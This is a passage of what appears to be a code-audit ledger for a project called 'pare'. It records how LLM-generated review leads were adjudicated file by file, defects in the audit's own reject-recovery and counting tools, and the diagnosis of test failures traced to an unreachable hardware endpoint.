   The p5 rejects file (6549 bytes / 90 not_json
   fragments) reassembles to 10 objects: the 4 kept
   leads (1:1 except `file`) plus 6 wrap-span extras —
   p5:5 (spans :3→:6), p5:6 (spans :5→:6), p5:23
   (spans :23→:24), p5:31 (spans :31→:32), p5:55
   (spans :55→:56), p5:69 (spans :68→:69) — each quote
   a true substring once the adjacent string literals
   are dequoted/joined (verified mechanically), all
   verdict "consistent"; not a verification gap, no
   lost leads, no new leads; left untouched for the
   step-8 manual p5-rejects review (dispatch-32
   precedent). p1/p2/p3 rejects 0 bytes. Slot
   re-check: 15th recorded slot deviation — via
   direct llama-server queries (egpu :8084, main
   :8081) instead of the manager /v1/models (:11434):
   the manager token file
   /etc/llama/manager-token.env is 640
   root:_llama-mgr, unreadable as `edible` (its
   not-world-readable state itself satisfies the S
   drift check); Qwen3.6-35B-A3B-UD-IQ4_NL_XL loaded
   on the egpu, Qwen3.8-27B-UD-Q6_K on main,
   gemma-4-26b-a4b-it-q4_k_m unloaded; reviewer-egpu
   pinned to the loaded Qwen3.6 — no impact;
   proceeded per the dispatch-19 precedent. 20th
   subagent write denial (20 denied vs 4 non-denied)
   — report returned in full in the RETURN and
   persisted by synthesis after re-adjudication +
   full 90-line re-read. RETURN "Ruled out: 21
   leads" = 19th recorded miscount (the body covers
   all 22 — the 4 p5 consistent claims were parked in
   the subagent's Notes and moved into Ruled-out per
   house style); the RETURN's p5 raw tallies
   (consistent=4 contradicted=0 cannot_tell=0) EXACT
   against the kept jsonl. **pare/tui/prefs.py
   complete: 22/22 leads adjudicated; zero findings
   (24th file fully adjudicated).**
  - `pare/tui/sources/fake_console.py` (dispatch 35,
   single task, 22 leads: p3(17)+p5(5); p1/p2/p4 are
   `{"none": true}` (15 bytes each), verified pre-
   dispatch) → no findings, all 22 ruled out: p3
   17/17 — the file is a purely synchronous in-
   memory double (sync-only TUI; the
   transcript.py/repeat_guard.py/prefs.py
   precedent): the 8 `__init__` constructor
   assignments — p3:33 `self._session = session`,
   p3:34 `self._buf = bytearray()`, p3:35
   `self._oldest_retained = 0`, p3:36
   `self._gaps: list[dict] = []`, p3:37
   `self._alive = True`, p3:38 `self._fail_read:
   Exception | None = None`, p3:39 `self._fail_send:
   Exception | None = None`, p3:40 `self.sent:
   list[bytes] = []` — single-threaded construction,
   no awaits; p3:44 `self._buf.extend(data)` in
   purely synchronous `feed`; p3:52
   `self._oldest_retained = min(head,
   self._oldest_retained + n)` is a read-modify-
   write on one line in synchronous `drop`; p3:56
   `self._gaps.append({...})` single append in sync
   `gap`; p3:64 `self._alive = False` in sync `die`;
   p3:67 `self._fail_read = exc` in sync
   `fail_next_read`; p3:70 `self._fail_send = exc`
   in sync `fail_next_send`; p3:81
   `exc, self._fail_send = self._fail_send, None`
   one-shot flag read and cleared in a single tuple
   assignment in `send`; p3:83
   `self.sent.append(bytes(data))` single append in
   `send`; p3:87 `exc, self._fail_read =
   self._fail_read, None` one-shot flag read and
   cleared in a single tuple assignment in `read`;
   no awaits anywhere — the 4 `async def` bodies
   (attach/status/send/read, :73/:76/:79/:85)
   contain no awaits (grep await|asyncio|Lock|
   thread|Thread = 0 over the file), so no await
   sits between any read and its dependent write.
   p5 5/5 — raw tallies over kept jsonl
   consistent=4/contradicted=0/cannot_tell=1
   (EXACT), verified by synthesis full re-read (all
   108 lines, every in-file cite): p5:19
   consistent, TRUE — `gap` builds exactly the
   documented dict shape (at_cursor/duration_s/
   reason/in_progress, :56–:61); p5:20 consistent,
   TRUE — :98 filters to gaps whose at_cursor falls
   in the read's byte window,
   `start <= g["at_cursor"] <= next_cursor` (the
   inclusive end next_cursor is the read's terminal
   cursor — the interval it traversed — matching
   the docstring; not a contradiction, no W
   finding); p5:47 consistent, TRUE — `drop`
   advances oldest_retained by n (:51–:52),
   evicting from the front of the buffer; p5:49
   consistent, TRUE — :52 clamps with min(head,
   ...) so oldest_retained can never run ahead of
   head; p5:50 cannot_tell — rationale comment; the
   cross-file referent
   (pare_hardware_mcp/ringbuffer.py:173-182, cited
   in-tree at :12-13; no lead cites :12-13) is
   absent from the repo, the venv, and the
   ArcticBase checkout (confirmatory find returned
   nothing); the :52 clamp implements the stated
   constraint, so the in-repo comment is not
   falsified by a direct read — no W finding. Quote
   check 22/22 hits, 0 mismatches, 0 NOTEs (+ 4/4
   p5 evidence hits; scratch
   /tmp/opencode/pare-audit/
   quote_check_fake_console35.py). Rejects: the p5
   rejects file (7913 bytes / 108 `not_json`
   line-fragments) reassembles to 12 objects = the
   5 kept leads (1:1 except `file`) + 7 extras —
   six `dropped`-bullet sub-claims (rejects line
   attribution :16 ×3 and :17 ×3, over source
   docstring :15–:18 — pure function of (cursor,
   oldest_retained); recomputed on every read; does
   not drain to zero after being reported; the
   counted bytes are excluded from data; they fell
   off the front of the ring buffer; they were
   never returned) + one class-docstring claim
   (rejects line :30, the class docstring at
   :29–:30 — read() reports the scripting
   conditions the way console_read would; its raw
   quote line carries an unescaped `"""`, the
   only object that does not strictly re-parse); 11
   consistent + 1 cannot_tell; not a verification
   gap, no lost leads, no new leads; left untouched
   for the step-8 manual p5-rejects review
   (dispatch-32 precedent). p1/p2/p3/p4 rejects 0
   bytes. Slot re-check: 16th recorded slot
   deviation — via direct llama-server queries
   (egpu :8084, main :8081) instead of the manager
   /v1/models (:11434): the manager token file
   /etc/llama/manager-token.env is 640
   root:_llama-mgr, unreadable as `edible` (its
   not-world-readable state itself satisfies the S
   drift check); Qwen3.6-35B-A3B-UD-IQ4_NL_XL
   loaded on the egpu, Qwen3.8-27B-UD-Q6_K on
   main, gemma-4-26b-a4b-it-q4_k_m unloaded;
   reviewer-egpu pinned to the loaded Qwen3.6 — no
   impact; proceeded per the dispatch-19 precedent.
   21st subagent write denial (21 denied vs 4
   non-denied) — report returned in full in the
   RETURN and persisted by synthesis after
   re-adjudication + full 108-line re-read (every
   in-file cite verified; no subagent ruling
   flipped). RETURN "Ruled out: 17 leads" = 20th
   recorded miscount (the body covers all 22 — the
   5 p5 entries were parked in the subagent's Notes
   and moved to Ruled-out per house style); the
   RETURN's p5 raw tallies (consistent=4/
   contradicted=0/cannot_tell=1) EXACT against the
   kept jsonl. **pare/tui/sources/fake_console.py
   complete: 22/22 leads adjudicated; zero findings
   (25th file fully adjudicated).**
- `pare/tools/static_analyze.py` (dispatch 36,
   single task, 21 leads: p2(1)+p4(2)+p5(18);
   p1/p3 are `{"none": true}` (15 bytes each),
   verified pre-dispatch) → no findings, all 21
   ruled out: p2:48 `except RuntimeError as exc:`
   guards the two docstring-declared failure modes
   (job state="failed" → RuntimeError _http.py:81-83;
   poll deadline → RuntimeError _http.py:85-88); the
   other escapes — httpx.HTTPStatusError from
   `raise_for_status` (_http.py:48/:54), httpx
   transport errors, `JSONDecodeError` from
   `resp.json()` — are the documented
   "caught by the executor" path, not a defect: the
   Tool base-class contract (agent_core/tools/
   base.py:28-30) requires errors to be returned as
   descriptive strings and states "Unhandled
   exceptions are caught by the executor and
   converted", and the executor's catch-all
   (agent_core/tools/executor.py:130-131) converts
   any escape to `f"Error in static_analyze: {exc}"`
   → surfaced to the operator, no crash, no silent
   loss. Q2 distinguished: its escape terminated at
   an unguarded do_GET with NO HTTP response
   (silent to the kiosk); this escape is caught and
   surfaced. The tool is unreachable by default
   (enable_apk_re_agents=False, config.py:37; the
   live daemon env carries only PARE_ARCTICBASE_URL
   + PARE_MANAGER_TOKEN); Q/Low considered and not
   filed — no operator-visible failure. p4:45 plain
   attribute read (requires validated at
   registration, executor.py:65-73; a None client
   fails on :47 and is likewise caught + surfaced).
   p4:47 the external effect is the HTTP POST /jobs
   + poll loop (run_to_completion _http.py:57-89
   via submit_job :42-49 / get_status :51-55); both
   failure paths surfaced. p5 18/18 — raw tallies
   over kept jsonl consistent=12/contradicted=0/
   cannot_tell=6 (EXACT); all 12 consistent
   verified TRUE (synthesis full re-read, all 58
   lines); 5 of the 6 cannot_tells resolved TRUE
   cross-file via the read-only grant to
   /mnt/secondary/apk-re-agents (HEAD 794844b —
   first use of this checkout) against the real
   pipeline file src/apk_re/coordinator/pipeline.py
   (findings under the shared volume :60 +
   :96-:119; AGENT_NAMES :26-:30; shared-volume→
   /work translate :135), 1 (p5:26, a usage
   recommendation) stands cannot_tell. The
   subagent's cross-file cites: `:60` and `:135`
   accurate; the AGENT_NAMES cite ":36" imprecise
   (real :26-:30; :36 is `else:` in __init__) —
   content correct, no lead changed class. 22nd
   subagent write denial (22 denied vs 4
   non-denied) — report returned in full in the
   RETURN and persisted by synthesis after
   re-adjudication + full 58-line re-read (every
   in-file cite verified; no subagent ruling
   flipped). RETURN "Ruled out: 9 leads" = 21st
   recorded miscount (the body covers all 21 — the
   12 consistent p5 entries were parked in the
   subagent's Notes and moved to Ruled-out per
   house style); the RETURN's p5 raw tallies
   (consistent=12/contradicted=0/cannot_tell=6)
   EXACT against the kept jsonl. Rejects: the p5
   rejects file (12065 bytes / 171 `not_json`
   line-fragments) reassembles to 19 objects = the
   18 kept leads (1:1 stream-order-identical, no
   `file` field) + 1 extra (rejects line 22, a
   description claim whose quote carries a spurious
   `"""` → gate-fail; subsumed by the kept p5:23
   lead); not a verification gap, no lost leads, no
   new leads; deferred to the step-8 manual
   p5-rejects review (dispatch-32 precedent);
   p1/p2/p3/p4 rejects 0 bytes. **pare/tools/
   static_analyze.py complete: 21/21 leads
   adjudicated; zero findings (26th file fully
   adjudicated).**
- `pare/tools/_http.py` (dispatch 37, task 1/1 — 21
   leads: 20 kept p1(5)+p4(3)+p5(12) plus 1 recovered
   pre-dispatch from the p1 rejects file; p2/p3 are
   `{"none": true}` (15 bytes each), verified
   pre-dispatch; report docs/audit/qwen/verified/
   pare_tools__http.1.verified.md, persisted by
   synthesis after re-adjudication — 23rd denied
   write): zero findings, all 21 ruled out. p1 5-of-5
   kind over-label (no p1 lead cites a wait; the only
   wait, `await asyncio.sleep` :89, is the lead the
   gate rejected for an off-by-one citation and was
   dispatched as p1-rec:89). p4:37 zero-I/O
   construction; :44/:53 loud-not-guarded —
   `raise_for_status()` raises and the escape reaches
   the executor catch-all (dispatch-36 mechanism).
   p5 measured consistent=11/contradicted=0/
   cannot_tell=1 vs the RETURN's 10/0/2 — 22nd
   recorded RETURN miscount; "Ruled out: 21" covered
   20 in the body (p5:26 parked in Notes, moved to
   Ruled-out per house style). p5:26 stands
   cannot_tell. LIFECYCLE resolved by synthesis (the
   brief asked, the RETURN did not answer): the
   httpx.AsyncClient is built once per process at
   `pare/agent.py:171-172` and `close()` (:39-40) has
   no caller in `pare/` — one unclosed pool per
   process, released at exit, default-off
   integration; observation, not a finding. Rejects:
   the p5 rejects file (7804 bytes / 108 `not_json`
   line-fragments) reassembles to exactly the 12 kept
   leads, 1:1, zero extras, zero unparsed tail — no
   lost leads. **pare/tools/_http.py complete: 21/21
   leads adjudicated; zero findings (27th file fully
   adjudicated).**
- `pare/tools/publish_finding.py` (dispatch 38, task
   1/1 — 19 leads: 17 kept p2(2)+p4(6)+p5(9) plus 2
   recovered pre-dispatch from the p5 rejects via
   docs/audit/qwen/reflow.py; p1/p3 are
   `{"none": true}` (15 bytes each); report
   docs/audit/qwen/verified/
   pare_tools_publish_finding.1.verified.md, persisted
   by synthesis after re-adjudication — 24th denied
   write): zero findings, all 19 ruled out. Both
   handlers (:70 slug read, :82 ArcticBase publish)
   convert to `_err` JSON (:97) rather than raising,
   and synthesis verified the hierarchies they rest
   on: ProjectSlugError over {NoProjectError,
   InvalidStoredSlugError} (project_slug.py:45/:49/
   :53); ArcticBaseError over {NotConfigured,
   Unreachable, PublishFailed, ContentTooLarge,
   UnpublishableKind} (arcticbase.py:49-:65), with
   transport errors wrapped into Unreachable at
   arcticbase.py:100. p4 4-of-6 kind over-label; the
   real effects :80/:81 are both handled. p5 9/9
   consistent, 0 cannot_tell. Counts clean — no RETURN
   miscount, the first since dispatch 32. Synthesis
   corrections (no ruling changed): the RETURN
   enumerated four of five ArcticBaseError subclasses
   while adjudicating the comment that says "five
   candidates"; and "finding not lost" overstates — a
   failed publish is reported, not retried or spooled.
   **pare/tools/publish_finding.py complete: 19/19
   leads adjudicated; zero findings (28th file fully
   adjudicated).**
- `pare/commands/_frida.py` (dispatch 39, task 1/1 —
   17 leads: 16 kept p2(1)+p5(15) plus 1 recovered
   pre-dispatch from the p5 rejects via reflow.py;
   p1/p3/p4 are `{"none": true}` (15 bytes each);
   report docs/audit/qwen/verified/
   pare_commands__frida.1.verified.md, persisted by
   synthesis after re-adjudication — 25th denied
   write): zero findings, all 17 ruled out. THIRD
   SYNTHESIS-SIDE FLIP: the subagent's F1 [W][Low]
   against the `unavailable` docstring (:23) was
   flipped — the lead's `claim` field narrows the
   quote ("enforcement OF THE UNAVAILABILITY STATUS"),
   the sentence is inherited verbatim from agent_core
   `WorkerManager.unavailable_reason`, and it is true
   on the plain reading: `unavailable()` enforces
   nothing while the pool gates (risk_pool.py:504),
   prompts (:511-521) and hard-fails a specless worker
   at `client_pool._ensure_connected` (KeyError). 8 of
   8 cannot_tell claims resolved cross-file, every
   agent_core cite re-verified by synthesis, two
   extended (p5:26's KeyError half; layer.py:67-68).
   `capture=False` verified on both halves: stores
   unconditionally (capture/layer.py:62-66), never
   substitutes (risk_pool.py:539 + layer.py:69-70).
   **pare/commands/_frida.py complete: 17/17 leads
   adjudicated; zero findings (29th file fully
   adjudicated).**

- `pare/tui/widgets/statusbar.py` (dispatch 40, task
   1/1 — 20 leads: 16 kept p3(4)+p5(12) plus 3
   recovered via reflow.py and 1 hand-transcribed;
   p1/p2/p4 are `{"none": true}` (15 bytes each), the
   file having zero awaits, zero async defs and zero
   try blocks; report docs/audit/qwen/verified/
   pare_tui_widgets_statusbar.1.verified.md, persisted
   by synthesis after re-adjudication — 26th denied
   write): zero findings, all 20 ruled out. p3 all four
   are assignments: :53/:54 in `__init__`, :67 in the
   `daemon_state` setter which validates against
   `_DAEMON_LABELS` and raises BEFORE writing (:61-67),
   :76 delegating to it. p5 12/12 consistent and TRUE.
   The three recovered leads include two that the old
   reassembler could not see at all — a malformed
   object at :92 poisoned the buffer and swallowed
   them (fixed in 3c2a76e) — and the unparseable one
   became the hand-transcribed p5-hand:92, verified
   verbatim against line 92. p5-rec:10 resolved TRUE
   against tests/test_tui_app_integration.py:85/
   :99-101/:281: the status-line tests assert
   difference, never an exact string, which is the
   right pattern and is recorded as such so it is not
   later filed as a coverage gap. **pare/tui/widgets/
   statusbar.py complete: 20/20 leads adjudicated; zero
   findings (30th file fully adjudicated).**

- `pare/commands/snapshot.py` (dispatch 41, task 1/1
   — 20 leads: 14 kept p5 + 6 hand-transcribed p4;
   report docs/audit/qwen/verified/
   pare_commands_snapshot.1.verified.md, persisted by
   synthesis after re-adjudication — 27th denied
   write): **Q4 [Q][Medium] filed by synthesis**, 19
   ruled out. p5 10/10 consistent TRUE; all 4
   cannot_tell resolved TRUE against
   agent_core/capture/layer.py:55-74,
   agent_core/daemon.py:161-164 and
   pare/commands/_snapshot_render.py (38 lines, no
   imports but `annotations`, no I/O). The 6
   hand-transcribed p4 leads are all read-only store
   calls with guards at :42/:49/:51/:62. **Q4 is at
   snapshot.py:64 and no lead pointed at it** — it
   came from the p4 gap-fill, one step downstream of
   the `store.get` reads. pare/commands/snapshot.py
   complete: 20/20 leads adjudicated; 1 finding
   (31st file fully adjudicated).**

- `pare/tui/sanitize.py` (dispatch 42, task 1/1 — 10
   kept p5 leads; report docs/audit/qwen/verified/
   pare_tui_sanitize.1.verified.md, persisted by
   synthesis — 28th denied write): **X1 [X][High], X2
   [X][Low], X3 [X][Low] filed**, all 10 ruled out.
   p1/p2/p3/p4 `{"none": true}` and HAND-VERIFIED
   correct (zero awaits, try, `self.` writes or I/O;
   the grep hits for "except"/"overwrites" are comment
   false positives) — the dispatch-41 rule applied and
   cleared. p5 10/10 TRUE; p5:3 deliberately NOT
   flipped (the string carries no escape; X1 is that
   the renderer manufactures one); p5:10 resolved
   consistent — the clip STRUCTURE mirrors
   agent_core/adapters/cli.py:35-45 exactly while the
   character class differs in both directions.
   **pare/tui/sanitize.py complete: 10/10 leads
   adjudicated; 3 findings (32nd file fully
   adjudicated).**

## Inventory quality

- p5 PARAPHRASE DRIFT (recorded 2026-11-24, dispatch 39): the p5 `claim` field
  is the pass's restatement of the `quote`, and it can be NARROWER or more
  specific than the quote. Instance: pare/commands/_frida.py p5:23 — quote
  "Advisory only — enforcement stays in RiskAwareToolPool.call_tool", claim
  "Enforcement OF THE UNAVAILABILITY STATUS stays in
  RiskAwareToolPool.call_tool". A reviewer that adjudicates the `claim` can
  manufacture a W finding out of the paraphrase; this one did, and it became
  the audit's third synthesis-side flip. Adjudicate the QUOTE; read `claim` as
  the pass's interpretation of it, not as the documented text.

- REJECT-RECOVERY GAP, the audit's most serious instrument defect (found and
  measured 2026-11-25, dispatch 48; supersedes the dispatch-47 figure of 42 and
  the dispatch-43 "zero genuinely new" all-clear, both of which had the same
  cause). The full correction lives in the Status section under WHAT "FULLY
  ADJUDICATED" ASSERTS. In short: rejects split into `not_json` fragments
  (reassembled, and recovered into briefs from dispatch 38 on) and
  `quote_mismatch` rows (the wrapped-quote class itself — complete lead objects
  needing only `reflow.locate`), and `mkbrief.py` recovered only the former, so
  NOT ONE `quote_mismatch` lead entered ANY brief in ANY dispatch.
  `sweep_rejects.py`, which this ledger had named as the authority, could not
  see the class either: its row was gated on `if extras or unparse:`, hiding
  every purely-`quote_mismatch` pass file and making its `quote_mismatch`
  column dead code that always printed 0. Both fixed 2026-11-25. Live numbers:
  run `.venv/bin/python docs/audit/qwen/sweep_rejects.py`. At the time of
  writing, 222 deduped locatable never-adjudicated leads across 11 source
  files, 201 of them in the two CLOSED files `pare/agent.py` and
  `pare/tui/app.py`.
  THE TRANSFERABLE LESSON, which is the user's own standing rule and was
  violated here by this synthesis: a fact-gathering step must be more robust
  than its subject, and a count must never be trusted from the tool that has
  an interest in it. The conclusion "concentrated in files closed before
  dispatch 38" survived five dispatches because the only instrument that could
  have falsified it shared the blind spot. Two independent measurements now
  agree; that agreement is the evidence, not either tool's output alone.

Carried from `docs/audit/notes.md` (Inventory quality section; counts
stopped — cite the commands there):

- 3 cap failures at 16k (2 p5 + p6 full); the two p5 re-runs clean at 32k;
  p6 split into p6a/p6b/p6c subsets.
- p6a_code degenerated into 1650 field-per-line fragments → 185 objects
  recovered via `docs/audit/qwen/recover_p6.py` (0 gate failures).
- GATE LOOPHOLE closed 2026-11-15 (`check_object` now rejects non-dicts;
  residual dict-with-bad-quote shape recorded, deliberately unfixed).
- 37 passes finished 0-byte (29 p5, 6 p4, 2 p2) → all recovered via
  `recover_fragments.py` (+481 rows, re-gated); standing invariant: no pass
  may finish with a 0-byte .jsonl (census.py enforces).
- Evidence citations are UNVALIDATED by the gate:
  `.venv/bin/python docs/audit/qwen/evcheck.py docs/audit/qwen/out` — 961
  checkable rows, 14 inaccurate (10 off-by-one, 4 nowhere; the 4 nowhere
  hand-checked genuine, zero invented evidence).
- p6 summaries are partial by product design; p6c_gapfill is authoritative
  for pare/config.py.
- Observed in this synthesis so far: p2 part-B mislabels part-C
  `create_task` sites (pare/agent.py:266 — instance #1); p2 part-B
  mislabels awaits INSIDE `try:` blocks as "un-try'd" (pare/tui/app.py
  :655/:711, p2-B:22/23 — instance #1 of that sub-flavor;
  pare/tui/panes/uart.py:393, p2-B:10 — instance #2, the await sits
  inside a try/finally and its unguardedness is filed as A2); p4
  over-labels `kind` (pare/agent.py:391 — a `Path` construction labeled
  `fs_query`, instance #1; pare/tui/app.py:647 — a `functools.partial`
  kwarg line labeled `subprocess`, the spawn actually in
  pare/tui/daemon_lifecycle.detect_or_spawn, whose shielded await is
  guarded at :654–660; pare/tui/panes/uart.py:237/389/467 — all 3 p4
  leads labeled `db`: an MCP read, a device write, a daemon-session
  send, instance #3; pare/tui/daemon_lifecycle.py p4:485/491/529/532 —
  the `_signal_group` killpg calls labeled `system_info`, and p4:295/306
  — the two `mkdir` calls labeled `fs_query`, instance #4;
  scripts/live_worker_lifecycle.py p4:27/63/147 — a string-constant
  assignment labeled `fs_query`, a `WorkerSpec` construction labeled
  `subprocess`, an `import` statement labeled `file_read`, instances
  #5–#7; pare/arcticbase.py:42 — the `_URL_ENV` string-constant
  assignment labeled `env_read`, the file never reads `os.environ`,
  instance #8 (recorded only in that dispatch's checklist — appended
  here); `pare/heartbeat.py` p4:1 (line 75) — `ensure_workbench`
  labeled `fs_query`, it is HTTP (the client is `ArcticBaseClient`,
  agent.py:263–265), instance #9; p4:2 (line 79) — a `json.dumps`
  kwarg line labeled `file_write`, local serialization whose only
  effect is the same guarded `upsert`, instance #10). The p2
  part-B synchronous-call mislabel sub-flavor's first
  instance: `pare/commands/mitm.py` p2-B:82 (line 82) — a
  synchronous `json.loads` labeled an un-try'd `await` (it is
  not an await at all, and it sits inside the guarded :81–87
  try); p4 kind UNDER-labels as `unknown`, `pare/
  commands/mitm.py` p4:72/73/77 (lines 72/73/77) — a lazy
  in-repo import, a local advisory-guard call, and an MCP
  tool call (a concrete effect exists for all three),
  instances #11–#13. The p2 part-B create_task mislabel's
  second instance: `pare/tui/session.py` p2-B:76 (line 76) —
  an `asyncio.create_task` site labeled an un-try'd await
  (instance #1 was pare/agent.py:266); p4 over-labels
  `kind`/`target`, `pare/tui/session.py` p4:58/75/89/110/
  127 (lines 58/75/89/110/127) — a zero-I/O ctor, a
  connect, a close, a send, and a receive all labeled kind
  `db` / target `computed` (the effects are socket
  operations, or none at all), instances #14–#18;
  `pare/tools/read_vault_doc.py` p4:46 (line 46) — an
  HTTP GET to the retrieval service labeled target
  `computed` (the "computed" value is the doc_id at
  :41; the effect is the retrieval-service call),
  instance #19. Scope overruns accepted and recorded
  (the
  over-covered rows are excluded from the next task's brief):
  pare/agent.py p3:34–49 (instance #1), pare/tui/app.py p3:36–55
  (instance #2).
- New rejects artifact class (dispatch 14, 2026-11-18): the
  `p4_external_effects__pare_tui_daemon_lifecycle.rejects.jsonl` (126
  fragments) and `p5_claims__pare_tui_daemon_lifecycle.rejects.jsonl`
  (693 fragments) are `not_json` line fragments from MULTI-LINE JSON
  emission (the pass printed each object across lines; the line-based
  gate recorded fragments). The p4 fragments reconstruct to EXACTLY the
  same 14 objects as the kept jsonl (0 lost). The p5 fragments
  reconstruct to the same 76 kept objects PLUS one malformed object lost
  to line-split recovery (source line 264: claim "The spawn_cmd
  parameter defaults to [`\"pare-daemon\"`]" — unescaped quotes broke
  the JSON — about `detect_or_spawn`, verdict "consistent"). Synthesis
  verified that claim TRUE by full source read (:258
  `spawn_cmd: list[str] | None = None`, :270 `cmd = list(spawn_cmd) if
  spawn_cmd is not None else ["pare-daemon"]`); it is recorded in the
  task 2 report Notes and NOT re-verified as a lead (the kept 76 covers
  the same source range). The class recurred in dispatch 16: the
  `p5_claims__scripts_live_worker_lifecycle.rejects.jsonl` (180
  fragments) reconstruct to 20 objects — 14 EXACT duplicates of the
  kept 14 (0 appended, the kept set fully accounted for) plus 6 gate
  failures, all one NEW sub-flavor: the multi-line emission dropped the
  literal leading `\n` inside the `print("\n<n>. …")` strings, so the
  reconstructed quotes no longer match the source exactly (e.g.
  reconstructed `print("5. unload — …")` vs source
  `print("\n5. unload — …")` :107). The gate correctly rejected them;
  not lost leads, not new leads.

## Tests

- **STEP 4 DONE 2026-11-26. THE RECORDED CAUSE WAS WRONG AND IS SUPERSEDED.**
  The old entry here attributed the failures to the dependency bump: "All 65
  pre-existing ... the venv's agent_core moved 1.10 to 1.13 on 2026-11-07,
  after the last TUI test change". **agent_core is irrelevant.** Measured this
  session:
  - `env PARE_WORKERS_YAML_PATH=/dev/null .venv/bin/python -m pytest -q` ->
    **3 failed / 660 passed / 7 skipped in 71.84s.** One environment variable
    turned 65 failures into 3, and an hour-plus run into 72 seconds.
  - ROOT CAUSE: `pare/tui/app.py:413` `_build_uart_pane()` resolves the pane's
    console source through `hardware_endpoint()` (`pare/tui/app.py:120-138`),
    which falls back to `workers.yaml` when `PARE_TUI_HARDWARE_ENDPOINT` is
    unset. `workers.yaml:116` is `endpoint: http://100.97.133.126:9102/mcp`
    with `connect_timeout: 20` -- the bench Pi, **measured unreachable this
    session** (100% packet loss; curl timed out). So every test that mounts the
    app builds a REAL `McpConsoleSource` against a dead host, the pane's
    message loop blocks, and `pilot._wait_for_screen`'s `call_later` counter
    never reaches zero (`textual/pilot.py:524`). 30s there plus ~30s unwinding
    `_shutdown()` -> `_prune()` -> `gather()` = the 61.7s per test measured on
    a single case.
  - HOW IT WAS FOUND, in three measurements and no theorising: (1) one test run
    ALONE also fails, so the failure is NOT isolation-sensitive -- that single
    measurement eliminates the whole test-interaction and leaked-global-state
    hypothesis space; (2) a bare Textual 8.2.8 app enters `run_test()` in
    **0.01s** in this same venv, so Textual and the environment are fine and it
    is PARE's app; (3) one variable changed
    (`PARE_WORKERS_YAML_PATH=/dev/null`) flips that test from 61.7s FAIL to
    3.66s PASS. Filed as **Q9**.
- **The green baseline, and its 3 residuals.** 2 x
  `test_risk_overrides_coverage` are expected and DOCUMENTED as such at
  `QUICKSTART.md:157-159` ("fails without the worker packages, by design").
  1 x `test_tui_approval.py::test_pane_poller_keeps_making_progress_while_modal_is_open`
  is a FLAKY TIMING ASSERTION, not a defect: `tests/test_tui_approval.py:150`
  asserts `ticks >= expected * 0.7` where
  `expected = elapsed / _POLLER_INTERVAL`, against wall clock, and it **passed
  3/3 when run alone** while failing in a full run on a box also running two
  llama-servers and a reviewer dispatch. Filed as **Q10**. So the suite is
  effectively GREEN apart from two failures the docs already declare by design.
- Gates used for verification work in this phase (per audit plan -- no product
  code changes, so the full suite is not re-run per round):
  `.venv/bin/python -m pytest --collect-only -q` (cite the collection count,
  not a magic number) and the `docs/audit/qwen/test_run_inventory.py` gate
  regression tests (15), which are in testpaths.
- **For any FULL run, set `PARE_WORKERS_YAML_PATH` or
  `PARE_TUI_HARDWARE_ENDPOINT` first**, or the result depends on whether the
  bench Pi happens to be powered on.
- Still pending in step 4: branch coverage, and the 4 `*_live` files
  (arcticbase_client, health_arcticbase, heartbeat, publish_finding), which are
  real-service-dependent -- see **Q11** for an inconsistency among them.

- **p4 UNDER-DETECTION ON INDIRECTLY-BOUND RECEIVERS
  (found dispatch 41, 2026-11-25).** p4_external_effects emitted
  `{"none": true}` for pare/commands/snapshot.py, which makes six
  capture-store calls (`store.recent` :36/:41, `store.get` :45/:48/:58,
  `store.search` :50). The pass's taxonomy covers them — it emits
  `"kind": "db"` leads for pare/capture_store.py, pare/tui/panes/uart.py and
  pare/tui/session.py — so this is under-detection, not a taxonomy gap. The
  distinguishing feature: the receiver is bound indirectly at :25
  (`store = getattr(ctx.agent, "capture_store", None)`), so no call site
  names a literal I/O object. CONSEQUENCE, and the reason this matters: the
  six calls were hand-transcribed into the dispatch brief, and the Medium
  finding Q4 sits one step downstream of them — an empty p4 file is NOT
  evidence that a file performs no I/O. ACTION FOR THE REMAINING DISPATCHES
  AND FOR STEP 8: before accepting a `{"none": true}` p4, grep the file for
  calls on a locally-bound object and check them by hand. Files still ahead
  with the same shape should be assumed affected until checked.

- **THE CARRY CONTEXT'S CONFIRMED-FINDINGS SECTION WAS STALE FROM ~DISPATCH
  15 TO DISPATCH 41 (found and repaired 2026-11-25).** A3, Q1, Q2, Q3, W2,
  W3 and W4 were filed into this file but never appended to
  docs/audit/qwen/verified/established_context.md, whose "Confirmed findings"
  section held only A1, A2 and W1 — 3 of 10 — while every brief instructed
  the reviewer "do not re-file a finding it already records". EXPOSURE, stated
  plainly rather than minimized: for ~26 dispatches a reviewer could have
  re-filed one of the seven and synthesis would have had to catch it. None
  did, which is weak evidence rather than none — the per-file scoping means a
  reviewer rarely has another file's finding in view, and synthesis
  re-adjudicates every RETURN against the repo regardless. Repaired by
  appending all seven (anchors re-verified against the tree) plus Q4, so the
  section now holds 11. STRUCTURAL FIX so it cannot recur: the reviewer now
  reads docs/audit/qwen/verified/carry_context.md, which is GENERATED from
  the archive by docs/audit/qwen/mkcarry.py — the findings section can no
  longer drift from its source by hand, because it is derived from it. Run
  mkcarry.py as part of every closeout, after the archive's new block.

- **COVERAGE GAPS IN `pare/tui/app.py`, REPORTED BY THE G4+G5 DISPATCH AND
  DELIBERATELY NOT FILED AS FINDINGS (2026-11-27).** Six of that dispatch's
  eight findings were of the form "X has no dedicated test". They are recorded
  here rather than in the register because **none of them alleges a false
  statement**: nothing in the code or docs claims these are covered, and this
  register's bar is docs-vs-code drift and code defects. They are nonetheless
  true and worth having in one place if a TUI test pass is ever opened:
  - `is_sendable` (`:215-219`) — a module-level function with no underscore,
    documented as "not blank, and not a bare `/`". **Verified: it appears at
    exactly two places in the repo, its definition `:215` and its single call
    `:803`, with zero test references.** Edge cases named by the dispatch
    (whitespace-only, slash-only) are untested.
  - `_sync_live_reply` / `_render_live_reply` (`:756-789`) — the generation
    anti-stale mechanism. Untested, and the subtlest thing in the file.
  - `_submit_line` (`:798-820`) — echo-first and send-failure behaviour.
  - `_on_daemon_message` (`:822-842`) — all three dispatch branches.
  - `watch_theme` (`:878-884`) — the skip-if-unchanged and persist paths.
  - **F5 is the exception and is REFUTED on its own terms.** It claimed
    `tests/test_tui_app_integration.py:923-924`'s comment — "Independent of an
    inherited SIGHUP disposition (e.g. `nohup pytest` leaves it SIG_IGN, and
    the app correctly declines to install then)" — asserts coverage of the
    SIG_IGN path that the test does not provide. **It asserts no such thing.**
    The comment sits on `:925`
    `monkeypatch.setattr(signal, "getsignal", lambda sig: signal.SIG_DFL)` and
    explains WHY that patch is needed: without it the test inherits the
    runner's disposition, and under `nohup pytest` the app would correctly
    decline to install the handler and the test would fail spuriously. It
